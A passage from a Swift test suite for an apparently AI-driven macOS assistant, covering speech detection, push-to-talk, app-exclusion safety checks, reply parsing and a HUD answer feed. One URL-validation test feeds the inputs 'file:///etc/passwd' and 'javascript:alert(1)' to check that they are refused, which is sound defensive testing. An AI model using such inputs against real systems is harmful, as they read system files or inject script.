            #expect(highSensEOS.feed(rms: rms, at: 0.24 + Double(step) * 0.04) == .none)
        }
        // Trails off into steady quiet room noise for 2.5 seconds -> MUST emit `.speechEnded`, NOT `.falseTriggerDiscarded`!
        var highSensEvent: LocalEOSDetector.Event = .none
        for step in 1...65 {
            let ev = highSensEOS.feed(rms: 0.0011, at: 11.24 + Double(step) * 0.04)
            if ev != .none {
                highSensEvent = ev
                break
            }
        }
        if case .speechEnded = highSensEvent {} else {
            Issue.record("Expected .speechEnded at high sensitivity after modulated speech, got \(highSensEvent)")
        }
    }

    /// Feeds speech-like sound with pauses of `pause` seconds (half a second in the first twelve), and returns when the
    /// utterance ended and how.
    private func endOfSpeech(
        _ eos: inout LocalEOSDetector, seconds: Double, pause: Double, words: Bool = true
    ) -> (time: Double, event: LocalEOSDetector.Event)? {
        var time = 0.0
        var lastPause = 0.0
        while time < seconds {
            time += 0.04
            let pause = time < 12 ? 0.5 : pause
            if time - lastPause > 3 + pause { lastPause = time - 0.04 }
            let quiet = time - lastPause > 3
            let event = eos.feed(rms: quiet ? 0.0004 : (Int(time * 25) % 2 == 0 ? 0.02 : 0.008), at: time)
            if event == .speechStarted { eos.recognizingSince = time }
            if words { eos.noteTranscriptUpdate(isFinal: false) }
            if event != .none && event != .speechStarted { return (time, event) }
        }
        return nil
    }

    @Test("Nobody is cut off for talking long, a radio still comes to an end, and a sound without words is dropped")
    func longSpeech() throws {
        var talking = LocalEOSDetector()
        #expect(endOfSpeech(&talking, seconds: 40, pause: 1.2) == nil)
        #expect(endOfSpeech(&talking, seconds: 200, pause: 0.5) == nil)

        var radio = LocalEOSDetector()
        let end = try #require(endOfSpeech(&radio, seconds: 200, pause: 1.2))
        #expect((45...50).contains(end.time))
        guard case .speechEnded = end.event else { return #expect(Bool(false), "\(end.event)") }

        var music = LocalEOSDetector()
        let noise = try #require(endOfSpeech(&music, seconds: 200, pause: 0.5, words: false))
        #expect((15...16).contains(noise.time))
        #expect(noise.event == .falseTriggerDiscarded)
    }

    @Test("H4: LocalEOSDetector adapts noise floor in 120s of steady background noise with zero dispatches")
    func localEOSSteadyNoiseNoDispatch() {
        var eos = LocalEOSDetector(sensitivity: 0.5, silenceTimeoutMs: 800)
        var endedCount = 0
        for step in 0..<3000 { // 120 seconds at 40ms/frame
            let ev = eos.feed(rms: 0.0045, at: Double(step) * 0.04)
            if case .speechEnded = ev {
                endedCount += 1
            }
        }
        #expect(endedCount == 0)
        #expect(eos.noiseFloorRMS >= 0.0045)
    }

    @Test("H4/VoiceGate: LocalEOSDetector accepts short single-syllable commands like Mute (~160ms)")
    func localEOSShortCommandAccepted() {
        var eos = LocalEOSDetector(sensitivity: 0.5, silenceTimeoutMs: 800)
        for i in 0..<5 { _ = eos.feed(rms: 0.0006, at: Double(i) * 0.04) }
        #expect(eos.feed(rms: 0.014, at: 0.20) == .none)
        #expect(eos.feed(rms: 0.016, at: 0.24) == .speechStarted)
        #expect(eos.feed(rms: 0.015, at: 0.28) == .none)
        #expect(eos.feed(rms: 0.012, at: 0.36) == .none)
        #expect(eos.feed(rms: 0.009, at: 0.40) == .none) // 160ms active speech span
        let end = eos.feed(rms: 0.0006, at: 1.24)
        if case .speechEnded = end {
            // expected
        } else {
            Issue.record("Expected short 160ms command to dispatch speechEnded, got \(end)")
        }
    }

    @Test("H7: PushToTalk cancels voice on slow Control chords (>180ms) instead of dispatching")
    func pttSlowChordCancelsListening() {
        var sm = PushToTalkStateMachine(trigger: .controlKey, holdThresholdMs: 180)
        let ctrlFlag: UInt64 = 0x0004_0000
        let cmdFlag: UInt64 = 0x0010_0000

        // Slow Ctrl+C after hold threshold
        #expect(sm.handle(.flagsChanged(flags: ctrlFlag, keyCode: 59, time: 1.00)) == .beginPreCapture)
        #expect(sm.handle(.tick(time: 1.25)) == .startListening)
        #expect(sm.handle(.keyDown(keyCode: 8, flags: ctrlFlag, time: 1.35)) == .cancelPreCapture)
        #expect(sm.handle(.flagsChanged(flags: 0, keyCode: 59, time: 1.45)) == .none)

        // Slow Ctrl+Click after hold threshold
        #expect(sm.handle(.flagsChanged(flags: ctrlFlag, keyCode: 59, time: 2.00)) == .beginPreCapture)
        #expect(sm.handle(.tick(time: 2.25)) == .startListening)
        #expect(sm.handle(.mouseDown(time: 2.40)) == .cancelPreCapture)
        #expect(sm.handle(.flagsChanged(flags: 0, keyCode: 59, time: 2.50)) == .none)

        // Slow Ctrl+Cmd after hold threshold
        #expect(sm.handle(.flagsChanged(flags: ctrlFlag, keyCode: 59, time: 3.00)) == .beginPreCapture)
        #expect(sm.handle(.tick(time: 3.25)) == .startListening)
        #expect(sm.handle(.flagsChanged(flags: ctrlFlag | cmdFlag, keyCode: 55, time: 3.30)) == .cancelPreCapture)
        #expect(sm.handle(.flagsChanged(flags: 0, keyCode: 59, time: 3.40)) == .none)
    }

    @Test("Settings that cannot be read are kept aside, so the next save does not destroy them", arguments: [HostSettings.storageKey, "ctrl.config.v1"])
    func configStorePreservesCorruptBackup(key: String) throws {
        let backing = InMemoryConfigBacking()
        let corrupt = Data("{not valid json".utf8)
        backing.writeData(corrupt, forKey: key)
        let store = HostSettingsStore(backing: backing)

        let loaded = store.load()
        #expect(loaded.modelID == Ctrl.defaultModelID)
        #expect(store.lastLoadError != nil)
        #expect(store.corruptBackupData() == corrupt)

        try store.save(loaded)
        #expect(store.corruptBackupData() == corrupt)
    }

    @Test("LiveVoiceCommand matches pause/resume/mute control variants without false positives")
    func liveVoiceCommandMatching() {
        #expect(LiveVoiceCommand.match("Pause control") == .pause)
        #expect(LiveVoiceCommand.match("pause, ctrl.") == .pause)
        #expect(LiveVoiceCommand.match("pause listening") == .pause)
        #expect(LiveVoiceCommand.match("Resume control!") == .resume)
        #expect(LiveVoiceCommand.match("resume ctrl") == .resume)
        #expect(LiveVoiceCommand.match("unpause control") == .resume)
        #expect(LiveVoiceCommand.match("Mute control") == .stopLive)
        #expect(LiveVoiceCommand.match("mute ctrl") == .stopLive)
        #expect(LiveVoiceCommand.match("stop listening") == .stopLive)
        #expect(LiveVoiceCommand.match("Hide control") == .dismissHUD)
        #expect(LiveVoiceCommand.match("dismiss ctrl") == .dismissHUD)
        #expect(LiveVoiceCommand.match("clear control") == .dismissHUD)
        // Must not fire inside normal sentences or bare "mute" (which is Tier 0 system audio mute)
        #expect(LiveVoiceCommand.match("mute") == nil)
        #expect(LiveVoiceCommand.match("can you pause control of the window") == nil)
        #expect(LiveVoiceCommand.match("open Claude and show me the review") == nil)
    }

    @Test("SafetyGate enforces Excluded Apps across tools and CaptureGeometry ignores macOS Dock/system overlays")
    func excludedAppsAndOcclusionLayerFiltering() throws {
        // Excluded Apps must block menu_bar, windows, browser, and pointer (both origin & drag destination)
        let excludedMenu = SafetyContext(
            toolName: "menu_bar",
            arguments: ToolArguments(["action": .string("list"), "app": .string("1Password")]),
            excludedBundleIDs: HostSettings.defaultExcludedBundleIDs,
            targetBundleID: "com.1password.1password"
        )
        if case .hardDeny(let risk, _) = SafetyGate.evaluate(excludedMenu) {
            #expect(risk == .excludedApp)
        } else {
            Issue.record("Expected menu_bar on 1Password to be hard-denied")
        }

        let excludedFocus = SafetyContext(
            toolName: "windows",
            arguments: ToolArguments(["action": .string("focus"), "app": .string("1Password"), "title_contains": .string("Vault")]),
            excludedBundleIDs: HostSettings.defaultExcludedBundleIDs,
            targetBundleID: "com.1password.1password"
        )
        if case .hardDeny(let risk, _) = SafetyGate.evaluate(excludedFocus) {
            #expect(risk == .excludedApp)
        } else {
            Issue.record("Expected windows focus on 1Password to be hard-denied")
        }

        let excludedBrowserArg = SafetyContext(
            toolName: "browser",
            arguments: ToolArguments(["action": .string("read_page"), "app": .string("1Password")]),
            excludedBundleIDs: HostSettings.defaultExcludedBundleIDs,
            targetBundleID: "com.1password.1password"
        )
        if case .hardDeny(let risk, _) = SafetyGate.evaluate(excludedBrowserArg) {
            #expect(risk == .excludedApp)
        } else {
            Issue.record("Expected browser tool targeting excluded app to be hard-denied")
        }

        let excludedBrowserFrontmost = SafetyContext(
            toolName: "browser",
            arguments: ToolArguments(["action": .string("read_page")]),
            frontmostAppName: "1Password",
            frontmostBundleID: "com.1password.1password",
            excludedBundleIDs: HostSettings.defaultExcludedBundleIDs
        )
        if case .hardDeny(let risk, _) = SafetyGate.evaluate(excludedBrowserFrontmost) {
            #expect(risk == .excludedApp)
        } else {
            Issue.record("Expected browser tool with excluded frontmost app to be hard-denied")
        }

        let allowedBrowserRead = SafetyContext(
            toolName: "browser",
            arguments: ToolArguments(["action": .string("read_page")]),
            frontmostAppName: "Google Chrome",
            frontmostBundleID: "com.google.Chrome",
            excludedBundleIDs: HostSettings.defaultExcludedBundleIDs
        )
        #expect(SafetyGate.evaluate(allowedBrowserRead) == .allow)

        // Phase 3: pointer targeting or dragging into an Excluded App is hard-denied silently
        let excludedPointer = SafetyContext(
            toolName: "pointer",
            arguments: ToolArguments(["action": .string("click"), "x": .int(500), "y": .int(500)]),
            frontmostAppName: "Safari",
            frontmostBundleID: "com.apple.Safari",
            excludedBundleIDs: HostSettings.defaultExcludedBundleIDs,
            targetBundleID: "com.1password.1password"
        )
        if case .hardDeny(let risk, _) = SafetyGate.evaluate(excludedPointer) {
            #expect(risk == .excludedApp)
        } else {
            Issue.record("Expected pointer click over 1Password to be hard-denied")
        }

        let excludedDragDest = SafetyContext(
            toolName: "pointer",
            arguments: ToolArguments(["action": .string("drag"), "x": .int(100), "y": .int(100), "to_x": .int(800), "to_y": .int(500)]),
            frontmostAppName: "Finder",
            frontmostBundleID: "com.apple.finder",
            excludedBundleIDs: HostSettings.defaultExcludedBundleIDs,
            secondaryTargetBundleID: "com.1password.1password",
            secondaryTargetAppName: "1Password"
        )
        if case .hardDeny(let risk, _) = SafetyGate.evaluate(excludedDragDest) {
            #expect(risk == .excludedApp)
        } else {
            Issue.record("Expected drag into 1Password to be hard-denied")
        }

        // Phase 3 Blocker #1: macOS 26.6.2 system overlays (Dock layer 20, Menubar layer 24,
        // Control Center layer 25, Window Server StatusIndicator, desktop widgets) MUST NOT occlude clicks,
        // while real app windows (layer 0), floating panels (layer 3/8), and app popup menus (layer 101) DO.
        #expect(!CaptureGeometry.isOccludingLayer(layer: 20, owner: "Dock"))
        #expect(!CaptureGeometry.isOccludingLayer(layer: 24, owner: "Window Server"))
        #expect(!CaptureGeometry.isOccludingLayer(layer: 25, owner: "Control Center"))
        #expect(!CaptureGeometry.isOccludingLayer(layer: 2_147_483_630, owner: "Window Server"))
        #expect(!CaptureGeometry.isOccludingLayer(layer: -2_147_483_601, owner: "Notification Center"))
        #expect(CaptureGeometry.isOccludingLayer(layer: 0, owner: "Safari"))
        #expect(CaptureGeometry.isOccludingLayer(layer: 3, owner: "1Password"))
        #expect(CaptureGeometry.isOccludingLayer(layer: 8, owner: "Finder"))
        #expect(CaptureGeometry.isOccludingLayer(layer: 101, owner: "Google Chrome"))

        // CaptureGeometry.offTarget catches an occluding floating/normal window covering the target click
        let clickEvs = EventPlanner.clickGlobal(x: 200, y: 200)
        let occludedStack = [
            StackedWindow(x: 100, y: 100, w: 300, h: 300, isTarget: false, owner: "1Password"),
            StackedWindow(x: 0, y: 0, w: 800, h: 600, isTarget: true, owner: "Safari"),
        ]
        let off = CaptureGeometry.offTarget(clickEvs, stack: occludedStack, pointer: (200, 200))
        #expect(off?.blocker?.owner == "1Password")
    }

    @Test("EventPlanner chunks UTF-16 unicode typing into <= 20 code unit events and splits newlines into Return")
    func unicodeChunking() {
        let text = String(repeating: "a", count: 45)
        let events = EventPlanner.typeUnicode(text)
        #expect(events.count == 3)
        #expect(events[0].text?.utf16.count == 20)
        #expect(events[1].text?.utf16.count == 20)
        #expect(events[2].text?.utf16.count == 5)

        let multi = EventPlanner.typeUnicode("line1\r\nline2\nline3")
        #expect(multi.allSatisfy { ev in ev.kind != .unicode || !(ev.text?.contains("\n") ?? false) })
        #expect(multi.filter { $0.kind == .keyDown && $0.key == "return" }.count == 2)
        #expect(multi.filter { $0.kind == .unicode }.compactMap(\.text) == ["line1", "line2", "line3"])
    }

    @Test("InputWatcher notices Esc Esc and when the user last did something, but not what ctrl does")
    func inputWatcherRules() {
        var watcher = InputWatcher()
        func stops(_ input: ObservedInput) -> Bool { watcher.observe(input) }
        #expect(watcher.idleSeconds(now: 5) == .infinity)
        #expect(!stops(ObservedInput(kind: .mouseDown, userData: Ctrl.eventTag, time: 1.0)))
        #expect(!stops(ObservedInput(kind: .mouseMove, time: 1.1)))
        #expect(!stops(ObservedInput(kind: .flagsChanged, time: 1.2)))
        #expect(watcher.idleSeconds(now: 5) == .infinity)
        for (time, kind) in [(2.0, ObservedInput.Kind.keyDown), (3.0, .mouseDown), (4.0, .scroll)] {
            #expect(!stops(ObservedInput(kind: kind, keyCode: kind == .keyDown ? 0 : nil, time: time)))
            #expect(watcher.idleSeconds(now: time + 1) == 1)
        }

        func escape(_ time: Double) -> Bool { stops(ObservedInput(kind: .keyDown, keyCode: Keys.escapeKeyCode, time: time)) }
        #expect(!escape(10))
        #expect(!escape(12), "too far apart")
        #expect(escape(12.4))
    }

    @Test("OpenTarget allows http/https/mailto and refuses dangerous schemes")
    func openTargetValidation() throws {
        #expect(try OpenTarget.linkURL("https://example.com/path")?.host == "example.com")
        #expect(try OpenTarget.linkURL("mailto:test@example.com?subject=Hi") != nil)
        #expect(try OpenTarget.linkURL("Ghostty") == nil)

        #expect(throws: OpenTarget.LinkError.scheme) {
            _ = try OpenTarget.linkURL("file:///etc/passwd")
        }
        #expect(throws: OpenTarget.LinkError.scheme) {
            _ = try OpenTarget.linkURL("javascript:alert(1)")
        }
    }

    // MARK: - HUD AnswerDeck, UserWords & ReplyLogWriter

    @Test("The model reads plain words for what is said now, and when and how for anything else")
    func userWords() {
        let now = Date()
        func ago(_ seconds: Double) -> Date { now.addingTimeInterval(-seconds) }
        let fresh = UserWords("open Notes", said: ago(3))
        #expect(fresh.line(startingTurnFrom: .commandBar, now: now) == "User: open Notes")
        #expect(fresh.lineDuringTurn(now: now) == "User (typed, 3s ago): open Notes")

        let late = UserWords("and Safari", source: .liveVoice, said: ago(40), circumstance: "while you were still working on the request before")
        let both = [late, fresh]
        #expect(both.text == "and Safari open Notes")
        #expect(both.source == .commandBar, "what was typed outranks the room")
        #expect([late].source == .liveVoice)
        let line = late.line(startingTurnFrom: both.source, now: now)
        #expect(line == "User (live-mic, 40s ago, while you were still working on the request before): and Safari")
        #expect(late.line(startingTurnFrom: .liveVoice, now: ago(39)) == "User (while you were still working on the request before): and Safari")

        // History shows the words without the notes.
        let cut = UserWords("no: the other one", circumstance: "after cutting off your speech, which got as far as \"Done (see: Notes).\"")
        let message = "Time: 2026-12-24 10:00 | Input: typed\n\n\(line)\n\(cut.line(startingTurnFrom: .commandBar, now: now))"
        #expect(UserWords.words(inMessage: message) == "and Safari\nno: the other one")
        #expect(UserWords.words(inMessage: "User: hi\n\nthere") == "hi\n\nthere")
        #expect(UserWords.words(inMessage: "[Screenshot s1] the User: field") == nil)
    }

    @Test("AnswerDeck isolates per-turn streams, appends additional replies chronologically, and updates scrollToken")
    func answerDeckIsolationAndAppendFeed() {
        var deck = AnswerDeck(capacity: 3)
        let t1 = UUID()
        let t2 = UUID()
        let t3 = UUID()

        // Turn 1 streams cleanly
        deck.appendStreamDelta(turnID: t1, prompt: "First", delta: "Hello ")
        let tok1 = deck.scrollToken
        deck.appendStreamDelta(turnID: t1, prompt: "First", delta: "world.")
        #expect(deck.visibleEntries.count == 1)
        #expect(deck.latest?.id == t1)
        #expect(deck.latest?.text == "Hello world.")
        #expect(deck.latest?.isStreaming == true)
        #expect(deck.scrollToken != tok1)

        // Turn 2 finishes with a silent UI action (empty finalText) while Turn 1 is still streaming:
        // MUST NOT clear or partially truncate Turn 1!
        deck.finishTurn(turnID: t2, prompt: "scroll down", finalText: "")
        #expect(deck.visibleEntries.count == 1)
        #expect(deck.latest?.id == t1)
        #expect(deck.latest?.text == "Hello world.")

        // Turn 1 finishes streaming
        deck.appendStreamDelta(turnID: t1, prompt: "First", delta: " Done.")
        deck.finishTurn(turnID: t1, prompt: "First", finalText: "Hello world. Done.")
        #expect(deck.latest?.text == "Hello world. Done.")
        #expect(deck.latest?.isStreaming == false)

        // Turn 3 emits a new answer -> appends below Turn 1 so BOTH remain visible in the auto-scrolling feed
        deck.appendStreamDelta(turnID: t3, prompt: "Second", delta: "Second reply")
        deck.finishTurn(turnID: t3, prompt: "Second", finalText: "Second reply")
        #expect(deck.visibleEntries.map(\.id) == [t1, t3])
        #expect(deck.visibleEntries[0].text == "Hello world. Done.")
        #expect(deck.visibleEntries[1].text == "Second reply")

        // Capacity trims oldest automatically
        let t4 = UUID()
        let t5 = UUID()
        deck.finishTurn(turnID: t4, prompt: "Third", finalText: "Third reply")
        deck.finishTurn(turnID: t5, prompt: "Fourth", finalText: "Fourth reply")
        #expect(deck.visibleEntries.map(\.id) == [t3, t4, t5])

        // Dismiss clears visible feed cleanly while keeping reopen available
        deck.dismiss()
        #expect(!deck.isVisible)
        #expect(deck.hasHistory)
        deck.reopenLatest()
        #expect(deck.visibleEntries.map(\.turnID) == [t3, t4, t5])
    }

    @Test("AnswerDeck splits multi-paragraph replies into staggered reading-paced blocks that expire top-to-bottom")
    func answerDeckReadingPacedBlockExpiry() {
        var deck = AnswerDeck(capacity: 10)
        let t0 = Date(timeIntervalSince1970: 10_000)
        let turn1 = UUID()
        let multiPara = """
        First paragraph with several words to read cleanly.

        Second paragraph explaining the next point clearly.

        Third closing paragraph.
        """
        deck.appendStreamDelta(turnID: turn1, prompt: "Explain", delta: "First paragraph")
        // Streaming entry must never expire mid-stream
        let prunedMidStream = deck.pruneExpired(at: t0.addingTimeInterval(100))
        #expect(!prunedMidStream)

        deck.finishTurn(turnID: turn1, prompt: "Explain", finalText: multiPara, now: t0)
        #expect(deck.visibleEntries.count == 3)
        let exp0 = deck.visibleEntries[0].expiresAt!
        let exp1 = deck.visibleEntries[1].expiresAt!
        let exp2 = deck.visibleEntries[2].expiresAt!
        #expect(exp0 > t0)
        #expect(exp1 > exp0)
        #expect(exp2 > exp1)

        // Hover pauses expiry cleanly by shifting all timestamps forward
        deck.shiftExpirations(by: 2.0)
        let prunedWhileHovered = deck.pruneExpired(at: exp0.addingTimeInterval(1.0))
        #expect(!prunedWhileHovered)

        // After shifted exp0 elapses, ONLY top block glides away while blocks 2 & 3 stay visible
        let prunedFirst = deck.pruneExpired(at: exp0.addingTimeInterval(2.1))
        #expect(prunedFirst)
        #expect(deck.visibleEntries.count == 2)
        #expect(deck.visibleEntries[0].text.contains("Second paragraph"))

        // After all blocks expire, feed clears cleanly while retaining reopen history
        let prunedAll = deck.pruneExpired(at: exp2.addingTimeInterval(3.0))
        #expect(prunedAll)
        #expect(!deck.isVisible)
        #expect(deck.hasHistory)
    }

    @Test("AnswerDeck preserves stable block IDs across split-token paragraph streaming and finishTurn")
    func answerDeckStableStreamingIDs() {
        var deck = AnswerDeck(capacity: 10)
        let turn = UUID()
        let t0 = Date(timeIntervalSince1970: 20_000)

        deck.appendStreamDelta(turnID: turn, prompt: "Test", delta: "First para", now: t0)
        deck.appendStreamDelta(turnID: turn, prompt: "Test", delta: "\n", now: t0)
        deck.appendStreamDelta(turnID: turn, prompt: "Test", delta: "\n", now: t0)
        deck.appendStreamDelta(turnID: turn, prompt: "Test", delta: "Second para", now: t0)
        #expect(deck.visibleEntries.count == 2)
        let streamedIDs = deck.visibleEntries.map(\.id)
        #expect(streamedIDs[0] != streamedIDs[1])
        #expect(deck.visibleEntries[0].text == "First para")
        #expect(deck.visibleEntries[1].text == "Second para")

        // finishTurn MUST preserve the exact same block IDs so SwiftUI triggers zero re-insertion transition!
        deck.finishTurn(turnID: turn, prompt: "Test", finalText: "First para\n\nSecond para", now: t0)
        #expect(deck.visibleEntries.map(\.id) == streamedIDs)
        #expect(deck.visibleEntries.allSatisfy { !$0.isStreaming && $0.expiresAt != nil })
    }

    @Test("ReplyLogWriter durably appends formatted markdown entries to disk")
    func replyLogWriterAppendsMarkdown() throws {
        let tmpDir = FileManager.default.temporaryDirectory.appendingPathComponent("ctrl-replies-\(UUID().uuidString)")
        defer { try? FileManager.default.removeItem(at: tmpDir) }
        let fileURL = tmpDir.appendingPathComponent("replies.md")
        let writer = ReplyLogWriter(fileURL: fileURL, enabled: true)

        try writer.append(prompt: "What was our last session?", reply: "You worked on sfnx.")
        try writer.append(prompt: "Second question", reply: "Here is reply two.")
        // Empty reply is ignored
        try writer.append(prompt: "scroll down", reply: "   ")

        let contents = try String(contentsOf: fileURL, encoding: .utf8)
        #expect(contents.contains("What was our last session?"))
        #expect(contents.contains("You worked on sfnx."))
        #expect(contents.contains("Second question"))
        #expect(contents.contains("Here is reply two."))
        #expect(!contents.contains("scroll down"))
    }

    @Test("SpeechTextSanitizer strips markdown syntax and URLs for natural TTS")
    func speechTextSanitizerCleansMarkdown() {
        let raw = """
        ### Summary
        - Fixed **`axSetValue`** in [Executor.swift](file:///tmp/Executor.swift).
        Check https://example.com/some/long/path?x=1 for details.
        ```swift
        let hidden = 42
        ```
        """
        let clean = SpeechTextSanitizer.cleanForSpeech(raw)
        #expect(!clean.contains("#"))
        #expect(!clean.contains("**"))
        #expect(!clean.contains("`"))
        #expect(!clean.contains("file://"))
        #expect(!clean.contains("let hidden = 42"))
        #expect(clean.contains("Summary"))
        #expect(clean.contains("Fixed axSetValue in Executor.swift."))
        #expect(clean.contains("example.com"))
    }

    @Test("SentenceStreamBuffer emits sentences on real boundaries without splitting filenames or abbreviations")
    func sentenceStreamBufferBoundaries() {
        var buf = SentenceStreamBuffer()
        let first = buf.append("Checked Executor.swift ")
        #expect(first.isEmpty)
        let second = buf.append("e.g. version 1.2 works. ")
        #expect(second == ["Checked Executor.swift e.g. version 1.2 works."])
        let third = buf.append("Next sentence")
        #expect(third.isEmpty)
        let flushed = buf.flushRemaining()
        #expect(flushed == ["Next sentence"])
    }

    // MARK: - StructuredReply JSON Contract

    @Test("StructuredReply parses valid speak/print JSON when TTS is on and print-only JSON when TTS is off")
    func structuredReplyValidCases() throws {
        let onBoth = try StructuredReply.parse("{\"speak\": \"Done, sent it.\", \"print\": \"1. First\\n2. Second\"}", ttsEnabled: true)
        #expect(onBoth.speak == "Done, sent it.")
        #expect(onBoth.print == "1. First\n2. Second")
        #expect(onBoth.combinedDisplayText == "Done, sent it.\n\n1. First\n2. Second")

        let onSpeakOnly = try StructuredReply.parse("{\"speak\":\"All set.\",\"print\":\"\"}", ttsEnabled: true)
        #expect(onSpeakOnly.speak == "All set.")
        #expect(onSpeakOnly.print == "")
        #expect(onSpeakOnly.combinedDisplayText == "All set.")

        let onSilent = try StructuredReply.parse("{\"speak\":\"\",\"print\":\"\"}", ttsEnabled: true)
        #expect(onSilent.speak == "")
        #expect(onSilent.print == "")
        #expect(onSilent.combinedDisplayText == "")

        let offPrint = try StructuredReply.parse("{\"print\": \"Found 3 matches.\"}", ttsEnabled: false)
        #expect(offPrint.speak == "")
        #expect(offPrint.print == "Found 3 matches.")
        #expect(offPrint.combinedDisplayText == "Found 3 matches.")

        let offSilent = try StructuredReply.parse("{\"print\":\"\"}", ttsEnabled: false)
        #expect(offSilent.speak == "")
        #expect(offSilent.print == "")

        // #18: Fenced code blocks INSIDE `print` are valid JSON and must NOT be refused!
        let withCodeFence = try StructuredReply.parse(
            "{\"speak\":\"Run ls to list files.\",\"print\":\"```sh\\nls -la\\n```\"}",
            ttsEnabled: true
        )
        #expect(withCodeFence.speak == "Run ls to list files.")
        #expect(withCodeFence.print == "```sh\nls -la\n```")
    }

    @Test("A reply in the wrong format still says what it says, unless its JSON is broken")
    func replyAsWritten() {
        func read(_ raw: String, tts: Bool = true, evenIfBroken: Bool = false) -> StructuredReply? {
            StructuredReply(asWritten: raw, ttsEnabled: tts, evenIfBroken: evenIfBroken)
        }
        let both = StructuredReply(speak: "Hi.", print: "Hello there.")
        let json = #"{"speak": "Hi.", "print": "Hello there."}"#
        #expect(read("```json\n\(json)\n```") == both)
        #expect(read("Here you go: \(json)") == both)
        #expect(read(#"{"speak": "Hi.", "print": "Hello there.", "mood": "calm"}"#) == both)
        #expect(read(#"{"speak": "Hi."}"#) == StructuredReply(speak: "Hi.", print: ""))
        #expect(read(#"{"speak": "Hi.", "print": null}"#) == StructuredReply(speak: "Hi.", print: ""))
        #expect(read(json, tts: false) == StructuredReply(speak: "", print: "Hello there."))
        #expect(read(#"{"speak": "Hi.", "print": ""}"#, tts: false) == StructuredReply(speak: "", print: "Hi."))
        #expect(read(#"{"answer": "It is noon."}"#) == StructuredReply(speak: "It is noon.", print: "It is noon."))
        #expect(read("Done.") == StructuredReply(speak: "Done.", print: "Done."))
        #expect(read("Use `{}` for an empty set.")?.print == "Use `{}` for an empty set.")

        let broken = #"{"speak": "He said "hi".", "print": ""}"#
        #expect(read(broken) == nil)
        #expect(read(broken, evenIfBroken: true)?.print == broken)
        #expect(read("  ", evenIfBroken: true) == nil)
    }

    @Test("StructuredReply refuses speak when TTS is off, plus fences, plain text, missing keys, extra keys, and bad types")
    func structuredReplyRejections() {
        // Speech OFF forbids ANY "speak" key (even empty)
        #expect(throws: StructuredReplyError.speakForbiddenWhenSpeechOff) {
            _ = try StructuredReply.parse("{\"speak\": \"Hello\", \"print\": \"Hello\"}", ttsEnabled: false)
        }
        #expect(throws: StructuredReplyError.speakForbiddenWhenSpeechOff) {
            _ = try StructuredReply.parse("{\"speak\": \"\", \"print\": \"Hello\"}", ttsEnabled: false)
        }
        let offMsg = StructuredReplyError.speakForbiddenWhenSpeechOff.correctionPrompt(ttsEnabled: false)
        #expect(offMsg.contains("speech output is currently OFF"))
        #expect(offMsg.contains("{\"print\": \"...\"}"))

        // Markdown fences refused
        #expect(throws: StructuredReplyError.markdownFenced) {
            _ = try StructuredReply.parse("```json\n{\"speak\":\"Hi\",\"print\":\"\"}\n```", ttsEnabled: true)
        }

        // Plain text / non-object refused
        #expect(throws: StructuredReplyError.self) {
            _ = try StructuredReply.parse("Done.", ttsEnabled: true)
        }
        #expect(throws: StructuredReplyError.self) {
            _ = try StructuredReply.parse("Here you go: {\"speak\":\"Hi\",\"print\":\"\"}", ttsEnabled: true)
        }
        #expect(throws: StructuredReplyError.self) {
            _ = try StructuredReply.parse("[\"speak\", \"print\"]", ttsEnabled: true)
        }
        #expect(throws: StructuredReplyError.self) {
            _ = try StructuredReply.parse("   ", ttsEnabled: false)
        }

        // Missing required keys
        #expect(throws: StructuredReplyError.missingRequiredField("speak")) {
            _ = try StructuredReply.parse("{\"print\": \"Hello\"}", ttsEnabled: true)
        }
        #expect(throws: StructuredReplyError.missingRequiredField("print")) {
            _ = try StructuredReply.parse("{\"speak\": \"Hello\"}", ttsEnabled: true)
        }
        #expect(throws: StructuredReplyError.missingRequiredField("print")) {
            _ = try StructuredReply.parse("{}", ttsEnabled: false)
        }

        // Unknown keys
        #expect(throws: StructuredReplyError.unknownKeys(["extra"])) {
            _ = try StructuredReply.parse("{\"speak\":\"\",\"print\":\"\",\"extra\":\"nope\"}", ttsEnabled: true)
        }

        // Invalid field types (null, number, bool, array)
        #expect(throws: StructuredReplyError.invalidFieldType(key: "speak")) {
            _ = try StructuredReply.parse("{\"speak\": null, \"print\": \"\"}", ttsEnabled: true)
        }
        #expect(throws: StructuredReplyError.invalidFieldType(key: "print")) {
            _ = try StructuredReply.parse("{\"print\": 42}", ttsEnabled: false)
        }
        #expect(throws: StructuredReplyError.invalidFieldType(key: "print")) {
            _ = try StructuredReply.parse("{\"print\": [\"a\"]}", ttsEnabled: false)
        }
    }

    // MARK: - Voice Barge-In Detector & Interrupt Commands

    @Test("BargeInDetector ignores residual AEC echo and triggers within 120ms when user starts speaking")
    func bargeInDetectorWithAEC() {
        var detector = BargeInDetector(aecEnabled: true)
        let ambient = 0.0006

        // During convergence (0..160ms), initial AEC residual echo is sampled without triggering
        for step in 0..<4 {
            let fired = detector.feed(rms: 0.004, ambientNoiseFloor: ambient, isSpeaking: true, at: Double(step) * 0.04)
            #expect(!fired)
        }

        // Steady residual speaker bleed (~0.003–0.006 RMS) never self-triggers across 2 seconds
        for step in 4..<54 {
            let echoRMS = (step % 2 == 0) ? 0.003 : 0.0055
            let fired = detector.feed(rms: echoRMS, ambientNoiseFloor: ambient, isSpeaking: true, at: Double(step) * 0.04)
            #expect(!fired)
        }

        // Single brief click spike does not trigger
        let spike = detector.feed(rms: 0.04, ambientNoiseFloor: ambient, isSpeaking: true, at: 2.20)
        #expect(!spike)
        let quiet = detector.feed(rms: 0.003, ambientNoiseFloor: ambient, isSpeaking: true, at: 2.24)
        #expect(!quiet)

        // Sustained human speech (~0.06 RMS under VPIO) triggers immediately on the 3rd frame (120 ms)
        let f1 = detector.feed(rms: 0.055, ambientNoiseFloor: ambient, isSpeaking: true, at: 2.40)
        let f2 = detector.feed(rms: 0.062, ambientNoiseFloor: ambient, isSpeaking: true, at: 2.44)
        let f3 = detector.feed(rms: 0.058, ambientNoiseFloor: ambient, isSpeaking: true, at: 2.48)
        #expect(!f1)
        #expect(!f2)
        #expect(f3)

        // When playback stops, detector resets cleanly
        let afterStop = detector.feed(rms: 0.05, ambientNoiseFloor: ambient, isSpeaking: false, at: 2.52)
        #expect(!afterStop)
        #expect(detector.playbackStartedAt == nil)
    }

    @Test("BargeInDetector non-AEC fallback resists speaker playback bleed and still catches real speech levels")
    func bargeInDetectorWithoutAECFallback() {
        var detector = BargeInDetector(aecEnabled: false)
        let ambient = 0.0008

        // Convergence + quiet speaker bleed around 0.010 RMS when playbackRMS is 0.018 -> must not self-trigger
        for step in 0..<20 {
